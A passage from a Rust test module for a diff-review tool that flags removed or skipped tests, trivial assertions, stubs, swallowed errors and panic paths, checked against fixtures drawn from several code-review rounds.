            "    #[test] // was slow",
            // IR3-L-4
            "#[tokio::test(flavor = \"multi_thread\")]",
            "#[rstest(a, b)]",
            // A `#` straight after a name. This one was not read, the line rule wanting no
            // name before the `#`; up to edition 2018 `x#[test]` is the tokens `x`, `#`, `[`,
            // `test`, `]` to the compiler, and a macro can drop the name (from edition 2021 it
            // is an error).
            "let a = x#[test];",
        ] {
            let found: Vec<(EvidenceSignal, Side, u32)> =
                file_evidence(&removed("tests/x.rs", &[line, "fn t() {}"]))
                    .iter()
                    .map(|e| (e.signal, e.side, e.line))
                    .collect();
            assert_eq!(found, [(S::TestRemoved, Side::Old, 2)], "{line}");
            // adding one is not evidence of anything
            assert_eq!(signals(&added("tests/x.rs", &[line])), [], "{line}");
        }
        for line in [
            "#[testing]",
            "#[test_case(1)]",
            "#[cfg(test)]",
            "#![test]",
            "// #[test]",
            "let s = \"#[test]\";",
        ] {
            assert_eq!(signals(&removed("tests/x.rs", &[line])), [], "{line}");
        }
        // Vesper's second file
        let file = parse(
            "diff --git a/tests/raw_removed.rs b/tests/raw_removed.rs\n--- a/tests/raw_removed.rs\n+++ b/tests/raw_removed.rs\n@@ -1,3 +1,2 @@\n-#[r#test]\n fn check() {}\n fn stays() {}\n",
        )
        .unwrap()
        .remove(0);
        let items: Vec<(EvidenceSignal, Side, u32)> = file_evidence(&file)
            .iter()
            .map(|e| (e.signal, e.side, e.line))
            .collect();
        assert_eq!(items, [(S::TestRemoved, Side::Old, 1)]);
        // the third review's two patches (`tr1.patch`, `tr2.patch`): each gave nothing
        for body in [
            &[
                "-#[tokio::test(flavor = \"multi_thread\")]",
                "-async fn checks_the_ledger() {",
                "-    assert_eq!(ledger_total().await, 4);",
                "-}",
                "+// removed",
            ][..],
            &[
                "-#[",
                "-  test",
                "-]",
                "-fn checks_the_ledger() {",
                "-    assert_eq!(ledger_total(), 4);",
                "-}",
                "+// removed",
            ][..],
        ] {
            let items: Vec<(EvidenceSignal, Side, u32)> =
                file_evidence(&hunk_of("src/tr.rs", body))
                    .iter()
                    .map(|e| (e.signal, e.side, e.line))
                    .collect();
            assert_eq!(items, [(S::TestRemoved, Side::Old, 2)], "{body:?}");
        }
    }

    /// Second independent review, IR2-M-2: the rows of its table. Each compiles and behaves
    /// as its plain spelling does, and each left neither an item nor `syntax_unchecked`. All
    /// seven are items. The seventh was declared a miss until 2026-11-14 (review round 12):
    /// after `/* /* */ // */` the code view took the rest of the line for a comment, where
    /// the compiler nests block comments. The view now reads Rust as the compiler's lexer
    /// does, in plain code and inside another macro's body (the corpus expects both).
    #[test]
    fn the_rows_of_the_second_reviews_table() {
        let rows: &[(&[&str], &[Item])] = &[
            (
                &["+    let v = x.r#unwrap();"],
                &[(S::PanicPathAdded, Basis::Lexical, 11)],
            ),
            (
                &["+    let v = x.r#expect(\"set\");"],
                &[(S::PanicPathAdded, Basis::Lexical, 11)],
            ),
            (
                &["+    let v = it.map(Option::r#unwrap);"],
                &[(S::PanicPathAdded, Basis::Lexical, 11)],
            ),
            (
                &["+    #[r#ignore]", "+    fn t() {}"],
                &[(S::TestSkipped, Basis::Lexical, 11)],
            ),
            (
                &["+    let f = Option::<u32>::unwrap;"],
                &[(S::PanicPathAdded, Basis::Lexical, 11)],
            ),
            (
                &[
                    "+    #[cfg_attr(all(), cfg_attr(all(), ignore))]",
                    "+    fn t() {}",
                ],
                &[(S::TestSkipped, Basis::Lexical, 11)],
            ),
            // after a nested comment (declared a miss until the code view nested them)
            (
                &["+    /* /* */ // */ let v = Result::unwrap(x);"],
                &[(S::PanicPathAdded, Basis::Lexical, 11)],
            ),
        ];
        for (lines, expected) in rows {
            // the review's shape: a hunk at line 10 of an existing file, a comment line
            // before and after
            let mut text = format!(
                "--- a/src/x.rs\n+++ b/src/x.rs\n@@ -10,2 +10,{} @@\n // ctx\n",
                lines.len() + 2
            );
            for line in *lines {
                text.push_str(line);
                text.push('\n');
            }
            text.push_str(" // ctx\n");
            let file = parse(&text).unwrap().remove(0);
            assert_eq!(found(&file), *expected, "{lines:?}");
        }
        // the nested conditional skip on a line of 70 KB: the same answer
        let pad = "a".repeat(70_000);
        assert_eq!(
            found(&hunk_of(
                "tests/a.rs",
                &[&format!(
                    "+#[cfg_attr(all(), cfg_attr(all(), ignore))] // {pad}"
                )]
            )),
            [(S::TestSkipped, Basis::Lexical, 2)]
        );
        // since 0.11.0 (F2b) the allowance a nested `cfg_attr` applies is a suppression
        for (line, expected) in [
            (
                "+#[cfg_attr(all(), cfg_attr(ignore, allow(x)))]",
                &[(S::CheckSuppressed, Basis::Lexical, 2)][..],
            ),
            ("+#[cfg_attr(all(), serde(cfg_attr(all(), ignore)))]", &[]),
        ] {
            assert_eq!(
                found(&hunk_of("tests/a.rs", &[line, "+struct A;"])),
                expected,
                "{line}"
            );
            assert_eq!(
                found(&hunk_of("tests/a.rs", &[&format!("{line} // {pad}")])),
                expected,
                "{line}"
            );
        }
    }

    /// Review V3 round 4, VD3R4-M-1, and round 5, VD3R5-M-1: inside another macro's body the
    /// parser named no construct, and a rule that read one line could not follow an assertion
    /// over three. There was nothing, then a mark that it was not checked. Read as tokens it
    /// is the assertion it is, on its first line.
    #[test]
    fn a_construct_inside_a_macro_body_over_several_lines_is_read() {
        let forwarded = found(&new_file(
            "tests/m.rs",
            &[
                "macro_rules! outer {",
                "    ($($tt:tt)*) => { $($tt)* };",
                "}",
                "outer! {",
                "    assert!(",
                "        true",
                "    );",
                "}",
            ],
        ));
        assert_eq!(forwarded, [(S::TrivialAssert, Basis::Hunk, 5)]);
        // VD3R5-M-1: the outer macro on the same row is not the assertion. (Before: the mark,
        // on the line of the unread word.)
        let cases: &[(&[&str], &[Item])] = &[
            (
                &["outer! { assert!(", "    true", "); }"],
                &[(S::TrivialAssert, Basis::Hunk, 1)],
            ),
            (
                &[
                    "outer! { #[cfg_attr(",
                    "    miri,",
                    "    ignore",
                    ")] fn a() {} }",
                ],
                &[(S::TestSkipped, Basis::Hunk, 1)],
            ),
            (
                &["a!(); outer! { std::assert!(", "    true", "); }"],
                &[(S::TrivialAssert, Basis::Hunk, 1)],
            ),
            (
                &[
                    "outer! {",
                    "    #[cfg_attr(",
                    "        miri,",
                    "        ignore",
                    "    )]",
                    "    #[test]",
                    "    fn a() {}",
                    "}",
                ],
                &[(S::TestSkipped, Basis::Hunk, 2)],
            ),
            (
                &["outer! {", "    assert!(true);", "}"],
                &[(S::TrivialAssert, Basis::Lexical, 2)],
            ),
            (
                &["fn a() {", "    assert!(", "        true", "    );", "}"],
                &[(S::TrivialAssert, Basis::Hunk, 2)],
            ),
            // not trivial, inside a macro's body or outside, and not an assertion at all
            (
                &["fn a() {", "    assert!(", "        b()", "    );", "}"],
                &[],
            ),
            (
                &["outer! {", "    my_assert!(", "        true", "    );", "}"],
                &[],
            ),
            // (before: `syntax_unchecked`, since no rule could read it to its end)
            (
                &[
                    "outer! {",
                    "    assert!(b(), \"{}\", c(",
                    "        d",
                    "    ));",
                    "}",
                ],
                &[],
            ),
        ];
        for (body, expected) in cases {
            assert_eq!(found(&new_file("tests/m.rs", body)), *expected, "{body:?}");
        }
    }

    /// In a new file a panic path stands whatever attribute is above it. (These were the
    /// cases that fell short of the proof of test code, while there was one.)
    #[test]
    fn a_panic_path_in_a_new_file_stands_whatever_attribute_is_above_it() {
        let stands: &[(&[&str], u32)] = &[
            (&["#[test]", "fn a() {", "    f().unwrap();", "}"], 3),
            (
                &[
                    "#[tokio::test]",
                    "async fn a() {",
                    "    f().await.expect(\"x\");",
                    "}",
                ],
                3,
            ),
            // Vesper's reproductions: an attribute imported under a test framework's name, a
            // dependency renamed to a test framework's, and the same done to `test` itself
            (
                &[
                    "use tracing::instrument as rstest;",
                    "#[rstest]",
                    "pub fn production() {",
                    "    load().unwrap();",
                    "}",
                ],
                4,
            ),
            (
                &[
                    "use some_macros::passthrough as test;",
                    "#[test]",
                    "pub fn production() {",
                    "    load().unwrap();",
                    "}",
                ],
                4,
            ),
            // an attribute macro before the cfg, or around the item, may drop the cfg
            (
                &[
                    "#[strip]",
                    "#[cfg(test)]",
                    "pub fn production() {",
                    "    load().unwrap();",
                    "}",
                ],
                4,
            ),
            (
                &[
                    "#[strip]",
                    "mod outer {",
                    "    #[cfg(test)]",
                    "    pub fn production() {",
                    "        load().unwrap();",
                    "    }",
                    "}",
                ],
                5,
            ),
            // the function after the one under `cfg(test)` is not under it
            (
                &[
                    "#[cfg(test)]",
                    "fn helper() {}",
                    "fn real() {",
                    "    f().unwrap();",
                    "}",
                ],
                4,
            ),
        ];
        for (body, line) in stands {
            assert_eq!(
                found(&new_file("src/a.rs", body)),
                [(S::PanicPathAdded, Basis::Lexical, *line)],
                "{body:?}"
            );
        }
    }

    /// A hunk from the middle of a file proves nothing, whatever it shows: above it a comment
    /// can be open that ends on the attribute's own line, and then this function is in the
    /// program. Its panic path stands.
    #[test]
    fn a_hunk_from_the_middle_of_a_file_keeps_its_panic_path() {
        let middle = parse(
            "--- a/src/a.rs\n+++ b/src/a.rs\n@@ -40,4 +40,5 @@\n  notes\n #[cfg(test)] // */\n pub fn production() {\n+    load().unwrap();\n }\n",
        )
        .unwrap()
        .remove(0);
        assert_eq!(found(&middle), [(S::PanicPathAdded, Basis::Lexical, 43)]);
        for body in [
            &[
                " #[cfg(test)]",
                " mod checks {",
                "+    fn helper() { f().unwrap(); }",
                " }",
            ][..],
            &[
                "+#[cfg(test)]",
                "+fn helper() {",
                "+    f().unwrap();",
                "+}",
            ][..],
        ] {
            let items = found(&hunk_of("src/a.rs", body));
            assert_eq!(
                items.iter().map(|i| (i.0, i.1)).collect::<Vec<_>>(),
                [(S::PanicPathAdded, Basis::Lexical)],
                "{body:?}"
            );
        }
        let unseen = found(&hunk_of("tests/a.rs", &["+    f().unwrap();"]));
        assert_eq!(unseen, [(S::PanicPathAdded, Basis::Lexical, 2)]);
    }

    /// A panic path is read wherever it stands, in a hunk of any size, and only where it is a
    /// call: a longer name, a comment, a string, a bare name and a removed line are none.
    #[test]
    fn a_panic_path_is_read_wherever_it_stands_and_only_as_a_call() {
        // inside a macro's body
        assert_eq!(
            found(&hunk_of("src/a.rs", &["+    outer! { x.unwrap(); }"])),
            [(S::PanicPathAdded, Basis::Lexical, 2)]
        );
        // on a line of 70 KB (the parser did not read such a hunk, and it said so with a
        // second item, `syntax_unchecked`)
        let long = format!("+    f().unwrap(); // {}", "a".repeat(70_000));
        assert_eq!(
            found(&hunk_of("src/a.rs", &[long.as_str()])),
            [(S::PanicPathAdded, Basis::Lexical, 2)]
        );
        // after a line of 64 KiB of `}`
        let braces = format!("+{}", "}".repeat(64 << 10));
        assert_eq!(
            found(&hunk_of("src/big.rs", &[&braces, "+    y.unwrap();"])),
            [(S::PanicPathAdded, Basis::Lexical, 3)]
        );
        for line in [
            "+    x.unwrap_or(1);",
            "+    x.expect_err(\"e\");",
            "+    let s = \"a.unwrap()\"; // b.unwrap()",
            "+    unwrap(x);",
            "-    f().unwrap();",
        ] {
            assert_eq!(found(&hunk_of("src/a.rs", &[line])), [], "{line}");
        }
        // another language has no such rule
        assert_eq!(found(&hunk_of("a.py", &["+x.unwrap()"])), []);
    }

    /// The items of the line rules and of the token reader come out together: in line order,
    /// and on a line in the order of [`EvidenceSignal::ALL`].
    #[test]
    fn the_items_of_both_kinds_of_rule_keep_one_order() {
        let file = hunk_of(
            "src/a.rs",
            &[
                "+    let c = std::process::Command::new(\"x\");",
                "+    let v = unsafe { f() }.unwrap();",
                "+    todo!()",
                "+    #[allow(x)] #[ignore] fn t() { assert!(true); todo!(); a.unwrap(); }",
            ],
        );
        assert_eq!(
            found(&file),
            [
                (S::ProcessSpawn, Basis::Lexical, 2),
                (S::UnsafeAdded, Basis::Lexical, 3),
                (S::PanicPathAdded, Basis::Lexical, 3),
                (S::StubAdded, Basis::Lexical, 4),
                (S::CheckSuppressed, Basis::Lexical, 5),
                (S::TestSkipped, Basis::Lexical, 5),
                (S::TrivialAssert, Basis::Lexical, 5),
                (S::StubAdded, Basis::Lexical, 5),
                (S::PanicPathAdded, Basis::Lexical, 5),
            ]
        );
    }

    /// These are read on added lines only: removing a skip or a stub is the repair.
    #[test]
    fn removing_a_skip_a_trivial_assert_or_a_stub_is_not_evidence() {
        for (path, line) in [
            ("tests/a.rs", "#[ignore]"),
            ("tests/a.rs", "    assert!(true);"),
            ("src/a.rs", "    todo!()"),
            ("test_a.py", "@pytest.mark.skip"),
            ("a.py", "    raise NotImplementedError"),
        ] {
            assert_eq!(signals(&removed(path, &[line])), [], "{path}: {line}");
        }
    }

    #[test]
    fn labels_and_weights_are_the_documented_table() {
        let table: Vec<(&str, u32)> = EvidenceSignal::ALL
            .iter()
            .map(|s| (s.label(), s.weight()))
            .collect();
        assert_eq!(
            table,
            [
                ("unsafe_added", 4),
                ("process_spawn", 4),
                ("network_fetch", 3),
                ("dynamic_eval", 4),
                ("ci_privilege", 4),
                ("build_hook", 3),
                ("secret_like", 5),
                ("check_suppressed", 2),
                ("test_removed", 3),
                ("test_skipped", 3),
                ("trivial_assert", 3),
                ("stub_added", 3),
                ("error_swallowed", 3),
                ("panic_path_added", 3),
            ]
        );
        assert_eq!((Side::New.label(), Side::Old.label()), ("new", "old"));
        assert_eq!(
            (Basis::Lexical.label(), Basis::Hunk.label()),
            ("lexical", "hunk")
        );
        assert_eq!(EVIDENCE_BASIS, "lexical");
        assert_eq!(MAX_EVIDENCE_PER_FILE, 32);
        // the reader's items are merged by this order
        let mut ordered = EvidenceSignal::ALL;
        ordered.sort();
        assert_eq!(ordered, EvidenceSignal::ALL);
    }

    #[test]
    fn hunk_signals_agree_with_file_evidence() {
        let patch = "--- a/src/x.rs\n+++ b/src/x.rs\n@@ -1,2 +1,3 @@\n a\n+unsafe { f() }\n ctx\n@@ -10,2 +11,4 @@\n b\n+#[allow(x)]\n+let c = std::process::Command::new(\"x\");\n ctx\n";
        let file = parse(patch).unwrap().remove(0);
        let per_hunk: Vec<Vec<EvidenceSignal>> = (0..file.patch_twin.hunks.len())
            .map(|index| hunk_signals(&file, index).unwrap())
            .collect();
        assert_eq!(hunk_signals(&file, 2), None);
        assert_eq!(hunk_signals_alone(&file, 2, &FileKinds::of(&file)), None);
        assert_eq!(
            per_hunk,
            [
                vec![S::UnsafeAdded],
                vec![S::ProcessSpawn, S::CheckSuppressed]
            ]
        );
        for (hunk, signals) in file.patch_twin.hunks.iter().zip(&per_hunk) {
            let mut from_file: Vec<EvidenceSignal> = file_evidence(&file)
                .into_iter()
                .filter(|e| e.hunk == hunk.id)
                .map(|e| e.signal)
                .collect();
            from_file.sort();
            from_file.dedup();
            assert_eq!(&from_file, signals);
        }
    }

    #[test]
    fn a_prefix_token_needs_only_a_boundary_before() {
        assert!(token_in("def test_x():", "def test*", false));
        assert!(token_in("os.execvp(a)", "os.exec*", false));
        assert!(!token_in("pos.execvp(a)", "os.exec*", false));
        assert!(!token_in("xdef test_x", "def test*", false));
        // The byte before a prefix token, away from the start of the line.
        assert!(token_in("x = os.execvp(a)", "os.exec*", false));
        assert!(token_in("f(os.execvp(a))", "os.exec*", false));
        assert!(!token_in("x = a.os.execvp(a)", "os.exec*", false));
        assert!(!token_in("x = $os.execvp(a)", "os.exec*", false));
        assert!(!token_in("x = _os.execvp(a)", "os.exec*", false));
        assert!(token_in("a unsafe b", "unsafe", false));
    }
    /// Review V3 round 1, VD3-H-1: an attribute that only mentions `test` proves no test, so the
    /// panic path under it stands. Before, `#[cfg_attr(any(), test)]` on a production function
    /// made the item disappear.
    #[test]
    fn a_false_test_context_does_not_withdraw_a_panic_path() {
        let stands: &[(&[&str], bool)] = &[
            (
                &[
                    "+#[cfg_attr(any(), test)]",
                    "+pub fn production() {",
                    "+    load().unwrap();",
                    "+}",
                ],
                false,
            ),
            (
                &[
                    "+#[cfg_attr(feature = \"x\", test)]",
                    "+pub fn production() {",
                    "+    load().unwrap();",
                    "+}",
                ],
                false,
            ),
            // review V3 round 2, VD3R2-H-1: an unknown path that ends in `test` (it spells a
            // test, so it has the hint, and the item stands)
            (
                &[
                    "+#[my_framework::test]",
                    "+pub fn production() {",
                    "+    load().unwrap();",
                    "+}",
                ],
                true,
            ),
            (
                &[
                    "+#[my_attribute(test)]",
                    "+pub fn production() {",
                    "+    load().unwrap();",
                    "+}",
                ],
                false,
            ),
            (
                &[
                    "+#[cfg(not(test))]",
                    "+mod real {",
                    "+    pub fn production() {",
                    "+        load().unwrap();",
                    "+    }",
                    "+}",
                ],
                false,
            ),
            (
                &[
                    "+mod tests {",
                    "+    pub fn production() {",
                    "+        load().unwrap();",
                    "+    }",
                    "+}",
                ],
                false,
            ),
        ];
        for (body, hinted) in stands {
            let items: Vec<(EvidenceSignal, Basis, bool)> =
                file_evidence(&hunk_of("src/a.rs", body))
                    .iter()
                    .map(|e| (e.signal, e.basis, e.test_likely))
                    .collect();
            assert_eq!(
                items,
                [(S::PanicPathAdded, Basis::Lexical, *hinted)],
                "{body:?}"
            );
        }
        // and so does one under a real `#[cfg(test)]` in a new file: nothing is withdrawn
        let real = found(&new_file(
            "src/a.rs",
            &["#[cfg(test)]", "fn a() {", "    load().unwrap();", "}"],
        ));
        assert_eq!(real, [(S::PanicPathAdded, Basis::Lexical, 3)]);
    }

    /// Review V3 round 1, VD3-M-1: a change inside a construct that started on an unchanged
    /// line is a change to the construct, reported on the added line.
    #[test]
    fn an_added_line_inside_a_construct_that_spans_lines_is_evidence() {
        let assertion = found(&hunk_of(
            "tests/m.rs",
            &[
                " fn checks() {",
                "     assert!(",
                "-        computes_answer()",
                "+        true",
                "     );",
            ],
        ));
        assert_eq!(assertion, [(S::TrivialAssert, Basis::Hunk, 4)]);
        // Review V3 round 2, VD3R2-M-1: a construct that was already what it is now is not
        // added by a change to its message. Before, these three were reported. No token of
        // `todo!(` or of `assert!(true,` is on an added line: a string is blank, and what
        // follows the construct is not part of it.
        for (path, body) in [
            (
                "src/m.rs",
                &[" fn f() {", "     todo!(", "+        \"later\"", "     )"][..],
            ),
            (
                "src/m.rs",
                &[
                    " fn later() {",
                    "     todo!(",
                    "-        \"old message\"",
                    "+        \"new message\"",
                    "     )",
                ][..],
            ),
            (
                "tests/m.rs",
                &[
                    " fn check() {",
                    "     assert!(",
                    "         true,",
                    "-        \"old message\"",
                    "+        \"new message\"",
                    "     );",
                ][..],
            ),
        ] {
            assert_eq!(found(&hunk_of(path, body)), [], "{body:?}");
        }
        // a stub that replaces what was there is added, on the added line
        let stub = found(&hunk_of(
            "src/m.rs",
            &[
                " fn f() -> u8 {",
                "     compute(",
                "-        1",
                "+        todo!()",
                "     )",
            ],
        ));
        assert_eq!(stub, [(S::StubAdded, Basis::Lexical, 4)]);
        // an unchanged construct beside an added line is still not evidence
        let beside = found(&hunk_of(
            "tests/m.rs",
            &[" fn checks() {", "     assert!(true);", "+    let a = 1;"],
        ));
        assert_eq!(beside, []);
        // a `catch` whose empty block is on the next line
        let catch = found(&hunk_of(
            "web/a.ts",
            &[
                " try { work(); }",
                "-catch (e) { report(e); }",
                "+catch",
                "+{ }",
            ],
        ));
        assert_eq!(catch, [(S::ErrorSwallowed, Basis::Hunk, 3)]);
        let bound = found(&hunk_of(
            "web/a.ts",
            &[" try { work(); }", "+catch (e)", "+{}"],
        ));
        assert_eq!(bound, [(S::ErrorSwallowed, Basis::Hunk, 3)]);
        // a block with something in it is not
        let handled = found(&hunk_of(
            "web/a.ts",
            &[" try { work(); }", "+catch (e)", "+{ report(e); }"],
        ));
        assert_eq!(handled, []);
    }

    /// Third independent review, IR3-M-4. The parser took a macro's arguments as text with the
    /// whitespace removed, comments included, so `true // always` read `true//always` and the
    /// assertion was "not trivial"; nothing marked it, the word `assert` being the
    /// construct's own name. A comment is blank in the code view the tokens are cut from. The
    /// review's six patches: the first compiled and ran, `test checks ... ok`.
    #[test]
    fn a_comment_inside_an_assertion_is_no_token_of_it() {
        let trivial = |line: u32, basis: Basis| vec![(S::TrivialAssert, basis, line)];
        // `ca1.patch`, `ca2.patch`, `ca3.patch`: new files
        assert_eq!(
            found(&new_file(
                "src/ca1.rs",
                &[
                    "#[test]",
                    "fn checks() {",
                    "    assert!(",
                    "        true // always",
                    "    );",
                    "}",
                ]
            )),
            trivial(3, Basis::Hunk)
        );
        assert_eq!(
            found(&new_file(
                "src/ca2.rs",
                &[
                    "#[test]",
                    "fn checks() {",
                    "    assert!(",
                    "        true /* always */, \"msg\"",
                    "    );",
                    "}",
                ]
            )),
            trivial(3, Basis::Hunk)
        );
        assert_eq!(
            found(&new_file(
                "src/ca3.rs",
                &[
                    "#[test]",
                    "fn checks() {",
                    "    assert!(true /* always */);",
                    "    assert!(/* c */ true);",
                    "}",
                ]
            )),
            [
                (S::TrivialAssert, Basis::Lexical, 3),
                (S::TrivialAssert, Basis::Lexical, 4)
            ]
        );
        // `ca4.patch`, `ca5.patch`, `ca6.patch`: a change under an unchanged `assert!(`
        assert_eq!(
            found(&hunk_of(
                "src/ca4.rs",
                &[
                    " #[test]",
                    " fn checks() {",
                    "     assert!(",
                    "-        compute() == 4,",
                    "+        true, // compute() == 4",
                    "         \"msg\"",
                    "     );",
                    " }",
                ]
            )),
            trivial(5, Basis::Hunk)
        );
        assert_eq!(
            found(&hunk_of(
                "src/ca5.rs",
                &[
                    " #[test]",
                    " fn checks() {",
                    "     assert!(",
                    "-        compute() == 4",
                    "+        // compute() == 4",
                    "+        true",
                    "     );",
                    " }",
                ]
            )),
            trivial(6, Basis::Hunk)
        );
        assert_eq!(
            found(&hunk_of(
                "src/ca6.rs",
                &[
                    " #[test]",
                    " fn checks() {",
                    "     assert_eq!(",
                    "-        compute(),",
                    "-        4",
                    "+        true, // compute(),",
                    "+        true",
                    "     );",
                    " }",
                ]
            )),
            trivial(5, Basis::Hunk)
        );
    }

    /// Third independent review, IR3-M-3. Where the grammar read a comment and the compiler
    /// reads code, a construct that only the parser found left nothing: `įĪ` inside a block
    /// comment read as `/*` to the grammar's scanner, so the lines after it were a comment to
    /// the parser, and the call over three lines was found by no one. The code view is right
    /// about these lines, and the tokens are cut from it. The first compiled and ran to a
    /// panic.
    #[test]
    fn a_construct_the_grammar_took_for_a_comment_is_read() {
        // `gc1.patch`, `gc2.patch`, `gc3.patch`, `gc4.patch`
        assert_eq!(
            found(&new_file(
                "src/gc1.rs",
                &[
                    "pub fn production(x: Option<u32>) -> u32 {",
                    "    /* įĪ */ let v = x",
                    "        .unwrap",
                    "        (); // */",
                    "    v",
                    "}",
                ]
            )),
            [(S::PanicPathAdded, Basis::Hunk, 3)]
        );
        assert_eq!(
            found(&new_file(
                "src/gc2.rs",
                &[
                    "pub fn production(x: Option<u32>) -> u32 {",
                    "    let r#Ģ = 1; let v = x",
                    "        .unwrap",
                    "        (); // \"#",
                    "    ; v + r#Ģ",
                    "}",
                ]
            )),
            [(S::PanicPathAdded, Basis::Hunk, 3)]
        );
        assert_eq!(
            found(&new_file(
                "src/gc3.rs",
                &[
                    "#[test]",
                    "fn checks() {",
                    "    /* įĪ */ assert!(",
                    "        true",
                    "    ); // */",
                    "}",
                ]
            )),
            [(S::TrivialAssert, Basis::Hunk, 3)]
        );
        assert_eq!(
            found(&new_file(
                "src/gc4.rs",
                &[
                    "/* įĪ */ #[test] #[",
                    "    ignore] // */",
                    "fn checks() {",
                    "    assert_eq!(compute(), 4);",
                    "}",
                ]
            )),
            [(S::TestSkipped, Basis::Hunk, 1)]
        );
    }

    /// Third independent review, IR3-M-5. A method call with generic arguments was no
    /// construct to the parser, and the line rule wanted `(` straight after the name. Each of
    /// these compiles (`expect::<'static>` with a warning) and panics: `tf1.patch` to
    /// `tf5.patch`. The three with `::<>` were `syntax_unchecked`, the two with a lifetime
    /// nothing.
    #[test]
    fn a_method_call_with_generic_arguments_is_a_panic_path() {
        for call in [
            "b().unwrap::<>()",
            "b().expect::<>(\"no\")",
            "b().expect::<'static>(\"no\")",
        ] {
            let body = [
                "fn b() -> Option<u32> { None }",
                "pub fn production() -> u32 {",
                &format!("    let v = {call};"),
                "    v",
                "}",
            ];
            assert_eq!(
                found(&new_file("src/tf.rs", &body)),
                [(S::PanicPathAdded, Basis::Lexical, 3)],
                "{call}"
            );
        }
        for call in ["b().unwrap::<>()", "b().expect::<'_>(\"no\")"] {
            let body = [
                " fn b() -> Option<u32> { None }",
                " pub fn production() -> u32 {",
                "-    let v = b().unwrap_or(1);",
                &format!("+    let v = {call};"),
                "     v",
                " }",
            ];
            assert_eq!(
                found(&hunk_of("src/tf.rs", &body)),
                [(S::PanicPathAdded, Basis::Lexical, 4)],
                "{call}"
            );
        }
    }

    /// Review V3 round 1, VD3-L-1: more spellings of the same things.
    #[test]
    fn other_spellings_of_a_skip_a_swallowed_rejection_and_a_panic_path_are_evidence() {
        let lexical = |signal| vec![(signal, Basis::Lexical, 2)];
        assert_eq!(
            found(&hunk_of(
                "web/a.test.ts",
                &["+test.skipIf(isCI)(\"adds\", () => {});"]
            )),
            lexical(S::TestSkipped)
        );
        // the function form, in plain code and inside another macro's body
        for line in [
            "+let v = Result::unwrap(read());",
            "+let v = Option::expect(first(), \"one\");",
        ] {
            assert_eq!(
                found(&hunk_of("src/u.rs", &[line])),
                lexical(S::PanicPathAdded),
                "{line}"
            );
            assert_eq!(
                found(&hunk_of(
                    "src/u.rs",
                    &[&format!("+outer! {{ {} }}", &line[1..])]
                )),
                lexical(S::PanicPathAdded),
                "{line}"
            );
        }
        for line in [
            "+run().catch(() => {});",
            "+p.catch(()=>{});",
            "+p.catch(e => {});",
            "+p.catch((e) => { });",
            "+p.catch(async (e) => {});",
            "+p.catch(function () {});",
            "+p.catch(function(e) { });",
            // review V3 round 2, VD3R2-L-1: a default value that calls a function
            "+run().catch((error = fallback()) => {});",
            "+run().catch(function (error = fallback()) {});",
            "+run().catch(async (error = fallback(a, (b))) => {});",
            "+run().catch(function onError(error) {});",
        ] {
            assert_eq!(
                found(&hunk_of("web/p.ts", &[line])),
                [(S::ErrorSwallowed, Basis::Hunk, 2)],
                "{line}"
            );
        }
        // a handler that does something, a named handler, and other calls named catch are not
        for line in [
            "+p.catch((e) => { report(e); });",
            "+p.catch(report);",
            "+p.catch(() => report());",
            "+p.catch(() => ({}));",
            "+cache.catchUp(() => {});",
            "+p.catch();",
            "+p.catch((error = fallback() => {});",
            "+p.catch((error = fallback()) => { report(error); });",
        ] {
            assert_eq!(found(&hunk_of("web/p.ts", &[line])), [], "{line}");
        }
        // a conditional skip is still reported: under some configuration the test does not run
        assert_eq!(
            found(&hunk_of(
                "tests/t.rs",
                &["+#[cfg_attr(miri, ignore)]", "+#[test]", "+fn a() {}"]
            ))
            .iter()
            .map(|i| i.0)
            .collect::<Vec<_>>(),
            [S::TestSkipped]
        );
    }

    /// Review V3 round 2, VD3R2-H-2, round 3, VD3R3-H-2, and the second independent review,
    /// IR2-H-5. While a parser read the hunks, a review had budgets (bytes, then also the
    /// squares of bytes), a plan that spent them in the review's order, and a mark for the
    /// hunks left unread: whoever ordered the hunks decided which were parsed. There is no
    /// budget now. Each hunk's answer is its own, whatever stands before it in the review:
    /// the same files that once spent the budget after three hunks each give their item.
    #[test]
    fn every_hunk_of_a_review_is_read_whatever_came_before_it() {
        // each hunk: one added line of about 12 KB, then an added panic path
        let filler = format!("+    let x = {};", "1 + ".repeat(3_000) + "1");
        let files: Vec<ReviewFile> = (0..40)
            .map(|n| hunk_of(&format!("src/f{n}.rs"), &[&filler, "+    y.unwrap();"]))
            .collect();
        let ranked = crate::rank(&files);
        assert_eq!(ranked.len(), files.len());
        for (file, ranked) in files.iter().zip(&ranked) {
            // (before: `syntax_fragment` for the first three, then the item with
            // `syntax_unchecked` beside it)
            assert_eq!(found(file), [(S::PanicPathAdded, Basis::Lexical, 3)]);
            let items: Vec<(EvidenceSignal, Basis, u32)> = ranked
                .evidence
                .iter()
                .map(|e| (e.signal, e.basis, e.line))
                .collect();
            assert_eq!(items, [(S::PanicPathAdded, Basis::Lexical, 3)]);
        }
        // a review of typical size, forty hunks of 2 KiB with a panic path in each
        let filler = format!("+    let x = {};", "1 + ".repeat(500) + "1");
        for n in 0..40 {
            let file = hunk_of(&format!("src/t{n}.rs"), &[&filler, "+    y.unwrap();"]);
            assert_eq!(
                found(&file),
                [(S::PanicPathAdded, Basis::Lexical, 3)],
                "{n}"
            );
        }
        // hunks with nothing in them give nothing, whatever their size and their language
        let filler = format!("+    let x = {};", "1 + ".repeat(3_000) + "1");
        for file in [
            hunk_of("a.py", &[&filler]),
            hunk_of("src/removed.rs", &["-    y.unwrap();"]),
            hunk_of("src/plain.rs", &[&filler]),
        ] {
            assert_eq!(found(&file), [], "{}", file.path);
        }
        // a construct can open on an unchanged line and reach an added one
        assert_eq!(
            found(&hunk_of(
                "src/context.rs",
                &["     assert!(", "+        true", "     );"]
            )),
            [(S::TrivialAssert, Basis::Hunk, 3)]
        );
    }

    /// Second independent review, IR2-H-5, and the third, IR3-H-1. For some text the parser's
    /// time grew with the square of the length: `// todo`, a newline and `#!#!#!…` took 15 s
    /// at 64 KiB, and, inside the budget of squares that was sized on that text, the same
    /// with `&)` took 15 s at 8 KB and 118 s at 22 KB (release build). No count multiplied by
    /// a constant measured on one text bounds a parser on another. The reader of tokens has
    /// no such text: it does a bounded amount of work for each token. Here each unit the
    /// reviews found slow, and each word the reader looks from, is ranked at the two sizes of
    /// the third review and at two million bytes: on one line and a unit a line, under a word
    /// the parser read, as a new file and as a change.
    #[test]
    fn two_megabytes_of_any_text_cost_what_they_are_long() {
        for unit in [
            "&)",
            "#!",
            "a?b:",
            ".unwrap",
            "assert!(",
            "#[cfg_attr(",
            "::<",
            // more of the third review's slow pairs, and the reader's own long looks
            ",*",
            "->*",
            "a,",
